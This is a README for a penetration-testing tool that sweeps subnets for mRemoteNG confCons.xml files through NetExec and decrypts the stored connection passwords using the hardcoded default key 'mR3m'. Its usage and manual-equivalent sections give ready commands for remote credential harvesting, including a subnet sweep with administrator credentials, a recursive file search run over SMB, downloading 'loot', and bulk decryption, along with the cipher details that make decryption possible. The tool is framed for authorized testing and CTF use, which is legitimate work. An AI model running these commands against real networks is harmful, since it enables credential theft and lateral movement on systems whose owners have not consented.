# mremoteng-hunter

Discover and decrypt [mRemoteNG](https://mremoteng.org/) stored credentials in
one tool: sweep a subnet for `confCons.xml` with NetExec, then decrypt every
password natively — no external decrypt script required.

> [!WARNING]
> **Authorized use only.** For penetration testing under a signed engagement,
> CTF, and personal lab use. Using this against systems you do not own or lack
> written permission to test is illegal. You are responsible for how you use it.

## Why

mRemoteNG stores connection passwords in `confCons.xml` encrypted with
AES-GCM. When no custom master password is set it uses the hardcoded default
`mR3m`, so any read access to the file yields plaintext credentials
(CVE-2020-24307 and related). Standard post-exploitation loot on Windows
admin workstations.

## How it works

| Field | Value |
|-------|-------|
| KDF | PBKDF2-HMAC-SHA1, 32-byte key, iterations from `KdfIterations` (default 1000) |
| Cipher | AES-GCM (default `BlockCipherMode`) |
| Blob layout | `salt[16] \| nonce[16] \| ciphertext \| tag[16]`, base64 |
| Associated data | the 16-byte salt |
| Default password | `mR3m` |

Full-file encryption (`FullFileEncryption="true"`) and nested containers are
handled. CBC/CFB modes are uncommon and not yet supported.

## Install

```bash
git clone <this-repo> && cd mremoteng-hunter
python -m venv .venv && source .venv/bin/activate
pip install -e .
```

Remote discovery needs [NetExec](https://github.com/Pennyw0rth/NetExec) (`nxc`)
on PATH.

## Usage

Decrypt a file you already have:

```bash
mremoteng-hunter decrypt confCons.xml
mremoteng-hunter decrypt confCons.xml -p 'CustomMasterPass' -f json
```

Find config files locally (post-exploit on one box):

```bash
mremoteng-hunter discover --local /home --local 'C:\Users'
```

Sweep a subnet and download hits (NetExec):

```bash
mremoteng-hunter discover --targets 10.10.5.0/24 -u administrator -p 'Password7' -o loot/
```

Full chain — discover across a subnet then decrypt everything:

```bash
mremoteng-hunter run --targets 10.10.5.0/24 -u administrator -p 'Password7' -f table
```

Output formats: `table` (default), `json`, `csv`.

## Manual equivalent

This automates the classic workflow:

```bash
# 1. find files
nxc smb 10.10.5.0/24 -u administrator -p 'Password7' \
  -X 'Get-ChildItem -Path C: -Recurse -Filter *confCons.xml'
# 2. decrypt (what this tool reimplements natively)
#    https://github.com/haseebT/mRemoteNG-Decrypt
#    https://github.com/gquere/mRemoteNG_password_decrypt
```

## Development

```bash
pip install -e ".[dev]"
pytest -q
ruff check .
```

## References

- https://github.com/haseebT/mRemoteNG-Decrypt
- https://github.com/gquere/mRemoteNG_password_decrypt
- https://github.com/Pennyw0rth/NetExec
